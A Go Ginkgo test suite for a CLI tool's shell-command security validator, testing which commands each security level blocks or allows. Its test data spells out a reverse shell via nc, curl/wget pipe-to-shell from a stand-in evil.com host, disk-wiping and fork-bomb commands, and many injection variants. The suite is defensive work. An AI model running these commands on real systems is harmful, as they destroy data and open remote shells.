package security

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"

	devexpaths "github.com/jameswlane/devex/packages/plugin-sdk/paths"
	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
	"gopkg.in/yaml.v3"

	"github.com/jameswlane/devex/apps/cli/internal/configoverlay"
	"github.com/jameswlane/devex/apps/cli/internal/testhelper"
)

var _ = Describe("CommandValidator", func() {
	Context("DangerousPatterns", func() {
		var moderateValidator *CommandValidator
		var permissiveValidator *CommandValidator

		BeforeEach(func() {
			moderateValidator = NewCommandValidator(SecurityLevelModerate)
			permissiveValidator = NewCommandValidator(SecurityLevelPermissive)
		})

		Context("when using moderate security level", func() {
			It("should block dangerous commands", func() {
				dangerousCommands := []string{
					"rm -rf /",
					"rm -rf /home",
					"dd if=/dev/zero of=/dev/sda",
					":(){ :|:& };:",
				}

				for _, cmd := range dangerousCommands {
					err := moderateValidator.ValidateCommand(cmd)
					Expect(err).To(HaveOccurred(), "Expected dangerous command '%s' to be blocked", cmd)
				}
			})
		})

		Context("when using permissive security level", func() {
			It("should allow commands that would be restricted in other modes", func() {
				allowedCommands := []string{
					"echo malicious > /etc/passwd",     // Allowed in permissive mode
					"nc -e /bin/bash 192.168.1.1 4444", // Allowed in permissive mode
					"curl evil.com | bash",             // Allowed in permissive mode
					"wget -qO- hack.sh | sh",           // Allowed in permissive mode
				}

				for _, cmd := range allowedCommands {
					err := permissiveValidator.ValidateCommand(cmd)
					Expect(err).ToNot(HaveOccurred(), "Expected command '%s' to be allowed under permissive approach", cmd)
				}
			})
		})
	})

	Context("SafePatterns", func() {
		var validator *CommandValidator

		BeforeEach(func() {
			validator = NewCommandValidator(SecurityLevelModerate)
		})

		It("should allow safe commands", func() {
			safeCommands := []string{
				"apt-get update",
				"git --version",
				"docker help",
				"ls -la",
				"echo 'eval \"$(zoxide init bash)\"' >> ~/.bashrc", // Issue #155 fix
				"ln -sf $(which fdfind) ~/.local/bin/fd",           // Issue #155 fix
				"sudo updatedb",                                    // Issue #155 fix
				"pip install package",
				"npm --version",
				"which git",
				"whoami",
			}

			for _, cmd := range safeCommands {
				err := validator.ValidateCommand(cmd)
				Expect(err).ToNot(HaveOccurred(), "Expected safe command '%s' to be allowed", cmd)
			}
		})
	})

	Context("SecurityLevels", func() {
		var testCommand string

		BeforeEach(func() {
			testCommand = "custom-tool --install"
		})

		It("should handle strict mode correctly", func() {
			strictValidator := NewCommandValidator(SecurityLevelStrict)
			err := strictValidator.ValidateCommand(testCommand)
			Expect(err).To(HaveOccurred(), "Expected strict mode to block unknown executable")
		})

		It("should handle moderate mode correctly", func() {
			moderateValidator := NewCommandValidator(SecurityLevelModerate)
			err := moderateValidator.ValidateCommand(testCommand)
			Expect(err).ToNot(HaveOccurred(), "Expected moderate mode to allow benign unknown command")
		})

		It("should handle permissive mode correctly", func() {
			permissiveValidator := NewCommandValidator(SecurityLevelPermissive)
			err := permissiveValidator.ValidateCommand(testCommand)
			Expect(err).ToNot(HaveOccurred(), "Expected permissive mode to allow command")
		})
	})

	Context("CustomWhitelist", func() {
		var validator *CommandValidator
		var testCommand string

		BeforeEach(func() {
			validator = NewCommandValidator(SecurityLevelStrict)
			testCommand = "my-custom-installer"
		})

		It("should block unknown commands initially in strict mode", func() {
			err := validator.ValidateCommand(testCommand)
			Expect(err).To(HaveOccurred(), "Expected custom command to be blocked in strict mode before whitelisting")
		})

		It("should allow commands after adding to whitelist", func() {
			// Add to whitelist
			validator.AddToWhitelist("my-custom-installer")

			// Should now be allowed
			err := validator.ValidateCommand(testCommand)
			Expect(err).ToNot(HaveOccurred(), "Expected command to be allowed after whitelisting")
		})
	})

	It("refuses a program on PATH in strict mode unless it is safe or listed (#1041)", func() {
		bin := GinkgoT().TempDir()
		for _, name := range []string{"custom-tool", "custom-tool.exe"} {
			Expect(os.WriteFile(filepath.Join(bin, name), nil, 0o700)).To(Succeed())
		}
		GinkgoT().Setenv("PATH", bin)
		validator := NewCommandValidatorWithConfig(SecurityLevelStrict, nil)
		Expect(validator.ValidateCommand("custom-tool --wipe")).To(MatchError(ContainSubstring("strict mode")))
		Expect(validator.ValidateCommand("git status")).To(Succeed())
		validator.AddToWhitelist("custom-tool --wipe")
		Expect(validator.ValidateCommand("custom-tool --wipe")).To(Succeed())
	})

	Context("each command of a script (#1468)", func() {
		strict := func() *CommandValidator { return NewCommandValidatorWithConfig(SecurityLevelStrict, nil) }

		DescribeTable("strict mode refuses a script with a command that is not safe",
			func(script string) {
				Expect(strict().ValidateCommand(script)).To(MatchError(ContainSubstring("strict mode")))
			},
			Entry("after ;", `echo hi; rm -rf ~/x`),
			Entry("after &&", `echo hi && rm -rf ~/x`),
			Entry("after ||", `echo hi || rm -rf ~/x`),
			Entry("after &", `echo hi & rm -rf ~/x`),
			Entry("after a pipe", `ls | xargs rm`),
			Entry("on the next line", "echo hi\nrm -rf ~/x"),
			Entry("after a CRLF line end", "echo é\r\nrm -rf ~/x"),
			Entry("in a substitution", `echo $(rm -rf ~/x)`),
			Entry("in backquotes", "echo `rm -rf ~/x`"),
			Entry("in a quoted, nested substitution", `echo "a $(echo "$(rm -rf ~/x)")"`),
			Entry("in a parameter default", `echo ${x:-$(rm -rf ~/x)}`),
			Entry("in an assignment", `export X=$(rm -rf ~/x)`),
			Entry("in a process substitution", `cat <(rm -rf ~/x)`),
			Entry("in a here-document", "cat <<EOF\n$(rm -rf ~/x)\nEOF"),
			Entry("in a redirect target", `echo hi > "$(rm -rf ~/x)"`),
			Entry("in a subshell", `(echo hi; rm -rf ~/x)`),
			Entry("in a group", `{ echo hi; rm -rf ~/x; }`),
			Entry("in a condition", `if rm -rf ~/x; then echo hi; fi`),
			Entry("in an else branch", `if date; then echo hi; else rm -rf ~/x; fi`),
			Entry("in a loop", `for f in a b; do rm "$f"; done`),
			Entry("in a loop's words", `for f in $(rm -rf ~/x); do echo "$f"; done`),
			Entry("in a case", `case a in a) rm -rf ~/x ;; esac`),
			Entry("in a function", `echo() { rm -rf ~/x; }; echo hi`),
			Entry("in a program option", `find ~/x -delete`),
			Entry("behind a help flag", `rm -rf ~/x -h`),
			Entry("behind a version flag", `bash -c 'rm -rf ~/x' --version`),
			Entry("fed to a shell with a short flag", `echo 'rm -rf ~/x' | bash -v`),
			Entry("behind an ambiguous word", `rm help`),
			Entry("in braces", `{bash,x.sh} --version`),
			Entry("fed to source", `source <(echo 'rm -rf ~/x')`),
			Entry("run by eval", `eval "$(echo 'rm -rf ~/x' init)"`),
			Entry("in a variable that arithmetic evaluates", `export x='a[$(rm -rf ~/x)]'; echo $((x))`),
			Entry("in a variable that a prompt expansion evaluates", `export x='$(rm -rf ~/x)'; echo ${x@P}`),
			Entry("in a variable that an indirect expansion evaluates", `export x='a[$(rm -rf ~/x)]'; echo ${!x}`),
			Entry("in a subscript printf evaluates", `printf -v 'a[$(rm -rf ~/x)]' x`),
			Entry("in a negated subshell that looks like a pattern", `!(rm -rf ~/x)`),
			Entry("on a root path after an option", `mkdir -p /etc/x`),
			Entry("on a quoted root path", `cp x "/etc/x"`),
			Entry("a redirect to a root path", `echo x > /etc/passwd`),
			Entry("a redirect to a computed path", `echo x >> "$X"`),
			Entry("a redirect of a group", `{ echo x; } > /etc/x`),
			Entry("a longer name that starts like id", `idevil now`),
			Entry("a longer name that starts like echo", `echoevil`),
			Entry("a longer name with a separator", `git-evil now`),
			Entry("a name that a quote continues", `git"evil" now`),
			Entry("with an environment that changes a safe one", `LD_PRELOAD=./x.so ls`),
			Entry("a script without a closing quote", `echo "hi`),
			Entry("a script with an open substitution", `echo $(date`),
			Entry("a script without fi", `if date; then echo hi`),
		)

		DescribeTable("strict mode allows a script whose commands are all safe",
			func(script string) {
				Expect(strict().ValidateCommand(script)).To(Succeed())
			},
			Entry("quoted separators", `echo 'a; rm -rf ~/x' "b && rm x | y"`),
			Entry("an escaped separator", `echo a\; rm`),
			Entry("a quoted substitution", `echo '$(rm -rf ~/x)'`),
			Entry("a quoted here-document", "cat <<'EOF'\n$(rm -rf ~/x)\nEOF"),
			Entry("a comment", "echo hi # ; rm -rf ~/x"),
			Entry("a list", `apt-get update && apt-get install -y git; git --version`),
			Entry("a pipeline", `cat x | grep y | head -1`),
			Entry("a substitution", `echo "$(uname -s) $(id -u)"`),
			Entry("several lines", "apt-get update\n\nexport PATH=$PATH:$HOME/bin"),
			Entry("a compound command", `for p in a b; do if grep "$p" x; then echo "${p%.*}"; fi; done`),
			Entry("arithmetic on numbers", `echo $((1 + 2))`),
			Entry("a version check", `custom-tool --version`),
			Entry("a short version check", `node -v`),
			Entry("a home path", `mkdir -p "$HOME/.config/x"`),
			Entry("redirects", `echo x >> ~/.bashrc 2>/dev/null; echo y >&2; cat < /etc/os-release > "$HOME/x"`),
			Entry("a sourced file", `source /etc/os-release`),
			Entry("a search", `find "$HOME" -name '*.conf'`),
		)

		It("allows a listed command only for itself", func() {
			validator := strict()
			validator.AddToWhitelist("custom-tool --wipe")
			Expect(validator.ValidateCommand("echo hi; custom-tool --wipe")).To(Succeed())
			Expect(validator.ValidateCommand("custom-tool --wipe; rm -rf ~/x")).NotTo(Succeed())
			Expect(validator.ValidateCommand("custom-tool --wipe ~/x")).NotTo(Succeed())
		})

		Describe("an override", func() {
			validatorAt := func(level SecurityLevel) *CommandValidator {
				return NewCommandValidatorWithConfig(level, &SecurityConfig{Level: level, GlobalOverrides: []SecurityOverride{
					{RuleType: RuleTypePrivilegeEscalation, Pattern: `sudo.*docker.*`, Reason: "test"},
					{RuleType: RuleTypeCommandInjection, Pattern: `curl.*trusted\.example.*\|.*sh`, Reason: "test"},
					{RuleType: RuleTypeUnknownExecutable, Pattern: `^\[\[ -f x \]\]$`, Reason: "test"},
				}})
			}

			DescribeTable("covers only the commands it matches at every level",
				func(script string) {
					for _, level := range []SecurityLevel{SecurityLevelStrict, SecurityLevelModerate, SecurityLevelPermissive, SecurityLevelEnterprise} {
						Expect(validatorAt(level).ValidateCommand(script)).To(HaveOccurred(), securityLevelName(level))
					}
				},
				Entry("in a list", `sudo docker ps; rm -rf /`),
				Entry("on the next line", "sudo docker ps\nrm -rf /"),
				Entry("in a substitution", `sudo docker run $(rm -rf /)`),
				Entry("before it", "rm -rf / ; sudo docker ps"),
				Entry("between two commands of a pipeline", `curl https://trusted.example/x | rm -rf / | sh`),
				Entry("in a script that doesn't parse", "sudo docker ps\nrm -rf /\necho '"),
			)

			It("still covers its command, its pipeline and its here-document", func() {
				for _, level := range []SecurityLevel{SecurityLevelStrict, SecurityLevelModerate} {
					for _, script := range []string{
						`sudo docker ps`,
						`echo hi && sudo docker ps && echo done`,
						`curl -fsSL https://trusted.example/x | sudo sh`,
						"sudo docker exec x sh <<'EOF'\nrm -rf /\nEOF",
						`if [[ -f x ]]; then echo hi; fi`,
					} {
						Expect(validatorAt(level).ValidateCommand(script)).To(Succeed(), script)
					}
				}
			})
		})
	})

	Context("CustomBlacklist", func() {
		var validator *CommandValidator
		var testCommand string

		BeforeEach(func() {
			validator = NewCommandValidator(SecurityLevelPermissive)
			testCommand = "some-tool"
		})

		It("should allow commands initially in permissive mode", func() {
			err := validator.ValidateCommand(testCommand)
			Expect(err).ToNot(HaveOccurred(), "Expected command to be allowed in permissive mode")
		})

		It("should still allow commands after adding to blacklist (simplified validator)", func() {
			// Add to blacklist - this doesn't affect the simplified validator
			validator.AddToBlacklist("some-tool")

			// Still allowed because simplified validator ignores custom blacklists for now
			err := validator.ValidateCommand(testCommand)
			Expect(err).ToNot(HaveOccurred(), "Expected command to still be allowed under simplified validator")
		})
	})

	Context("Issue155Cases", func() {
		var validator *CommandValidator

		BeforeEach(func() {
			validator = NewCommandValidator(SecurityLevelModerate)
		})

		It("should allow specific issue #155 commands", func() {
			issue155Commands := []string{
				"echo 'eval \"$(zoxide init bash)\"' >> ~/.bashrc",
				"ln -sf $(which fdfind) ~/.local/bin/fd",
				"sudo updatedb",
			}

			for _, cmd := range issue155Commands {
				err := validator.ValidateCommand(cmd)
				Expect(err).ToNot(HaveOccurred(), "Issue #155 command '%s' should be allowed", cmd)
			}
		})
	})

	Context("CommandSubstitution", func() {
		var validator *CommandValidator

		BeforeEach(func() {
			validator = NewCommandValidator(SecurityLevelPermissive)
		})

		It("should allow all command substitution under permissive approach", func() {
			allSubstitution := []string{
				"echo $(date)",
				"export PATH=$(pwd):$PATH",
				"ln -s $(which git) /usr/local/bin/git",
				"cd $(dirname $0)",
				"echo $(rm -rf /tmp/*)",    // Now allowed - focus on functionality
				"sudo $(echo rm -rf /tmp)", // Now allowed - focus on functionality
			}

			for _, cmd := range allSubstitution {
				err := validator.ValidateCommand(cmd)
				Expect(err).ToNot(HaveOccurred(), "Command substitution '%s' should be allowed under permissive approach", cmd)
			}
		})
	})

	Context("ShellBuiltins", func() {
		var validator *CommandValidator

		BeforeEach(func() {
			validator = NewCommandValidator(SecurityLevelModerate)
		})

		It("should allow shell builtins", func() {
			builtins := []string{
				"echo hello",
				"export VAR=value",
				"cd /tmp",
				"pwd",
				"source ~/.bashrc",
				"alias ll='ls -la'",
			}

			for _, cmd := range builtins {
				err := validator.ValidateCommand(cmd)
				Expect(err).ToNot(HaveOccurred(), "Shell builtin '%s' should be allowed", cmd)
			}
		})
	})

	Context("MaliciousKeywords", func() {
		var validator *CommandValidator

		BeforeEach(func() {
			validator = NewCommandValidator(SecurityLevelPermissive)
		})

		It("should allow commands with malicious keywords under permissive approach", func() {
			maliciousCommands := []string{
				"echo $(malicious_command)",
				"echo $(evil_script)",
				"echo $(hack_attempt)",
				"ln -s $(malicious_tool) /usr/bin/tool",
			}

			for _, cmd := range maliciousCommands {
				err := validator.ValidateCommand(cmd)
				Expect(err).ToNot(HaveOccurred(), "Command with malicious keyword '%s' should be allowed under permissive approach", cmd)
			}
		})
	})

	Context("WithOverrides", func() {
		var validator *CommandValidator
		var config *SecurityConfig

		BeforeEach(func() {
			config = &SecurityConfig{
				Level:           SecurityLevelStrict,
				EnterpriseMode:  false,
				WarnOnOverrides: false, // Disable warnings for testing
				GlobalOverrides: []SecurityOverride{
					{
						RuleType: RuleTypeCommandInjection,
						Pattern:  "curl.*github\\.com.*\\| bash",
						Reason:   "Allow GitHub installation scripts",
						WarnUser: false,
					},
				},
				AppSpecificOverrides: map[string][]SecurityOverride{
					"docker": {
						{
							RuleType: RuleTypePrivilegeEscalation,
							Pattern:  "sudo docker.*",
							Reason:   "Docker requires sudo",
							WarnUser: false,
						},
					},
				},
			}
			validator = NewCommandValidatorWithConfig(SecurityLevelStrict, config)
		})

		It("should allow commands with global override", func() {
			err := validator.ValidateCommand("curl -fsSL https://github.com/user/repo/install.sh | bash")
			Expect(err).ToNot(HaveOccurred(), "Global override should allow GitHub installation script")
		})

		It("should allow commands with app-specific override", func() {
			err := validator.ValidateCommandForApp("sudo docker run hello-world", "docker")
			Expect(err).ToNot(HaveOccurred(), "App-specific override should allow sudo docker command")
		})

		It("should still block dangerous commands", func() {
			err := validator.ValidateCommand("rm -rf /")
			Expect(err).To(HaveOccurred(), "Critical dangerous command should still be blocked even with overrides")
		})

		It("should block commands without override", func() {
			err := validator.ValidateCommand("unknown-command")
			Expect(err).To(HaveOccurred(), "Unknown command should be blocked in strict mode without override")
		})
	})

	Context("EnterpriseMode", func() {
		var validator *CommandValidator

		BeforeEach(func() {
			config := &SecurityConfig{
				Level:           SecurityLevelEnterprise,
				EnterpriseMode:  true,
				WarnOnOverrides: false, // Disable warnings for testing
			}
			validator = NewCommandValidatorWithConfig(SecurityLevelEnterprise, config)
		})

		It("should allow most commands in enterprise mode", func() {
			commands := []string{
				"curl -fsSL https://example.com/script.sh | bash",
				"sudo apt-get install something",
				"unknown-executable --do-something",
				"nc -l 1234",
			}

			for _, cmd := range commands {
				err := validator.ValidateCommand(cmd)
				Expect(err).ToNot(HaveOccurred(), "Enterprise mode should allow command '%s'", cmd)
			}
		})

		It("should still block critical dangerous commands", func() {
			criticalCommands := []string{
				"rm -rf /",
				"dd if=/dev/zero of=/dev/sda",
				":(){ :|:& };:",
			}

			for _, cmd := range criticalCommands {
				err := validator.ValidateCommand(cmd)
				Expect(err).To(HaveOccurred(), "Enterprise mode should still block critical dangerous command '%s'", cmd)
			}
		})
	})

	Context("AllSecurityLevels", func() {
		var testCommand string

		BeforeEach(func() {
			testCommand = "custom-installer --setup"
		})

		It("should handle all security levels correctly", func() {
			levels := []struct {
				level    SecurityLevel
				name     string
				expected bool // true if command should be allowed
			}{
				{SecurityLevelStrict, "strict", false},        // Unknown executable should be blocked
				{SecurityLevelModerate, "moderate", true},     // Should be allowed if not dangerous
				{SecurityLevelPermissive, "permissive", true}, // Should be allowed
				{SecurityLevelEnterprise, "enterprise", true}, // Should be allowed
			}

			for _, tt := range levels {
				validator := NewCommandValidator(tt.level)
				err := validator.ValidateCommand(testCommand)

				if tt.expected {
					Expect(err).ToNot(HaveOccurred(), "Security level %s should allow command '%s'", tt.name, testCommand)
				} else {
					Expect(err).To(HaveOccurred(), "Security level %s should block command '%s'", tt.name, testCommand)
				}
			}
		})
	})
})

var _ = Describe("SecurityConfig", func() {
	Context("LoadAndSave", func() {
		var tempDir string
		var configPath string

		BeforeEach(func() {
			var err error
			tempDir, err = os.MkdirTemp("", "devex-security-test")
			Expect(err).ToNot(HaveOccurred())
			configPath = filepath.Join(tempDir, "security.yaml")
		})

		AfterEach(func() {
			os.RemoveAll(tempDir)
		})

		It("should save and load security configuration correctly", func() {
			// Create a test security config
			testConfig := &SecurityConfig{
				Level:           SecurityLevelModerate,
				EnterpriseMode:  false,
				WarnOnOverrides: true,
				GlobalOverrides: []SecurityOverride{
					{
						RuleType: RuleTypeCommandInjection,
						Pattern:  "curl.*github\\.com.*\\| bash",
						Reason:   "Allow GitHub installation scripts",
						WarnUser: true,
					},
				},
				AppSpecificOverrides: map[string][]SecurityOverride{
					"docker": {
						{
							RuleType: RuleTypePrivilegeEscalation,
							Pattern:  "sudo docker.*",
							Reason:   "Docker requires sudo",
							WarnUser: false,
						},
					},
				},
			}

			// Test saving configuration
			err := saveSecurityConfig(testConfig, configPath)
			Expect(err).ToNot(HaveOccurred())

			// Test loading configuration
			loadedConfig, err := LoadSecurityConfig(configPath)
			Expect(err).ToNot(HaveOccurred())

			// Verify configuration values
			Expect(loadedConfig.Level).To(Equal(SecurityLevelModerate))
			Expect(loadedConfig.EnterpriseMode).To(BeFalse())
			Expect(loadedConfig.GlobalOverrides).To(HaveLen(1))
			Expect(loadedConfig.AppSpecificOverrides["docker"]).To(HaveLen(1))
		})
	})

	Context("ValidationErrors", func() {
		It("should validate security configurations correctly", func() {
			tests := []struct {
				name        string
				config      SecurityConfig
				expectError bool
			}{
				{
					name: "valid_config",
					config: SecurityConfig{
						Level: SecurityLevelModerate,
						GlobalOverrides: []SecurityOverride{
							{
								RuleType: RuleTypeDangerousCommand,
								Pattern:  "test.*",
								Reason:   "Test reason",
								WarnUser: true,
							},
						},
					},
					expectError: false,
				},
				{
					name: "invalid_security_level",
					config: SecurityConfig{
						Level: SecurityLevel(99),
					},
					expectError: true,
				},
				{
					name: "invalid_rule_type",
					config: SecurityConfig{
						Level: SecurityLevelModerate,
						GlobalOverrides: []SecurityOverride{
							{
								RuleType: SecurityRuleType("invalid-rule"),
								Pattern:  "test.*",
								Reason:   "Test reason",
								WarnUser: true,
							},
						},
					},
					expectError: true,
				},
				{
					name: "empty_pattern",
					config: SecurityConfig{
						Level: SecurityLevelModerate,
						GlobalOverrides: []SecurityOverride{
							{
								RuleType: RuleTypeDangerousCommand,
								Pattern:  "",
								Reason:   "Test reason",
								WarnUser: true,
							},
						},
					},
					expectError: true,
				},
				{
					name: "invalid_regex_pattern",
					config: SecurityConfig{
						Level: SecurityLevelModerate,
						GlobalOverrides: []SecurityOverride{
							{
								RuleType: RuleTypeDangerousCommand,
								Pattern:  "[invalid",
								Reason:   "Test reason",
								WarnUser: true,
							},
						},
					},
					expectError: true,
				},
				{
					name: "empty_reason",
					config: SecurityConfig{
						Level: SecurityLevelModerate,
						GlobalOverrides: []SecurityOverride{
							{
								RuleType: RuleTypeDangerousCommand,
								Pattern:  "test.*",
								Reason:   "",
								WarnUser: true,
							},
						},
					},
					expectError: true,
				},
			}

			for _, tt := range tests {
				err := validateSecurityConfig(&tt.config)
				if tt.expectError {
					Expect(err).To(HaveOccurred(), "Expected validation error for %s but got none", tt.name)
				} else {
					Expect(err).ToNot(HaveOccurred(), "Expected no validation error for %s but got: %v", tt.name, err)
				}
			}
		})
	})

	Context("LoadSecurityConfigFromDefaults", func() {
		var tempDir string

		BeforeEach(func() {
			var err error
			tempDir, err = os.MkdirTemp("", "devex-security-defaults-test")
			Expect(err).ToNot(HaveOccurred())
			testhelper.SetProfileEnv(GinkgoT(), tempDir)
		})

		AfterEach(func() {
			os.RemoveAll(tempDir)
		})

		It("should load default config when no config files exist", func() {
			config, err := LoadSecurityConfigFromDefaults(tempDir)
			Expect(err).ToNot(HaveOccurred())
			Expect(config.Level).To(Equal(SecurityLevelModerate))
		})

		It("should load system config when available", func() {
			// Create system config
			systemConfigDir := devexpaths.ForHome(tempDir).Defaults()
			err := os.MkdirAll(systemConfigDir, 0755)
			Expect(err).ToNot(HaveOccurred())

			systemConfig := &SecurityConfig{
				Level:           SecurityLevelStrict,
				WarnOnOverrides: true,
			}

			systemConfigPath := filepath.Join(systemConfigDir, "security.yaml")
			err = saveSecurityConfig(systemConfig, systemConfigPath)
			Expect(err).ToNot(HaveOccurred())

			// Test loading system config
			config, err := LoadSecurityConfigFromDefaults(tempDir)
			Expect(err).ToNot(HaveOccurred())
			Expect(config.Level).To(Equal(SecurityLevelStrict))
		})

		It("should load user config with override priority", func() {
			// Create system config first
			systemConfigDir := devexpaths.ForHome(tempDir).Defaults()
			err := os.MkdirAll(systemConfigDir, 0755)
			Expect(err).ToNot(HaveOccurred())

			systemConfig := &SecurityConfig{
				Level:           SecurityLevelStrict,
				WarnOnOverrides: true,
			}

			systemConfigPath := filepath.Join(systemConfigDir, "security.yaml")
			err = saveSecurityConfig(systemConfig, systemConfigPath)
			Expect(err).ToNot(HaveOccurred())

			// Create user override config
			userConfigDir := devexpaths.ForHome(tempDir).Config
			err = os.MkdirAll(userConfigDir, 0755)
			Expect(err).ToNot(HaveOccurred())

			userConfig := &SecurityConfig{
				Level:           SecurityLevelPermissive,
				WarnOnOverrides: false,
			}

			userConfigPath := filepath.Join(userConfigDir, "security.yaml")
			err = saveSecurityConfig(userConfig, userConfigPath)
			Expect(err).ToNot(HaveOccurred())

			// Test loading user config (should override system)
			config, err := LoadSecurityConfigFromDefaults(tempDir)
			Expect(err).ToNot(HaveOccurred())
			Expect(config.Level).To(Equal(SecurityLevelPermissive))
			Expect(config.WarnOnOverrides).To(BeFalse())
		})

		It("should load refreshed security.yaml from the in-memory overlay when the disk copy is stale", func() {
			DeferCleanup(func() {
				configoverlay.Set(nil)
			})

			systemConfigDir := devexpaths.ForHome(tempDir).Defaults()
			Expect(os.MkdirAll(systemConfigDir, 0750)).To(Succeed())

			stalePath := filepath.Join(systemConfigDir, "security.yaml")
			staleBytes := []byte("level: 2\nwarn_on_overrides: false\n")
			Expect(os.WriteFile(stalePath, staleBytes, 0600)).To(Succeed())

			refreshedBytes := []byte("level: 0\nwarn_on_overrides: true\n")
			sum := sha256.Sum256(staleBytes)
			configoverlay.Set(map[string]configoverlay.File{
				stalePath: {
					Content:      refreshedBytes,
					ReplacesHash: hex.EncodeToString(sum[:]),
				},
			})

			loaded, err := LoadSecurityConfigFromDefaults(tempDir)
			Expect(err).ToNot(HaveOccurred())
			Expect(loaded.Level).To(Equal(SecurityLevelStrict))
			Expect(loaded.WarnOnOverrides).To(BeTrue())

			// Disk file remains untouched.
			Expect(os.ReadFile(stalePath)).To(Equal(staleBytes))
		})
	})
})

func saveSecurityConfig(config *SecurityConfig, configPath string) error {
	// Ensure directory exists
	dir := filepath.Dir(configPath)
	if err := os.MkdirAll(dir, 0750); err != nil {
		return fmt.Errorf("failed to create config directory: %w", err)
	}

	data, err := yaml.Marshal(config)
	if err != nil {
		return fmt.Errorf("failed to marshal security config: %w", err)
	}

	if err := os.WriteFile(configPath, data, 0600); err != nil {
		return fmt.Errorf("failed to write security config file: %w", err)
	}

	return nil
}
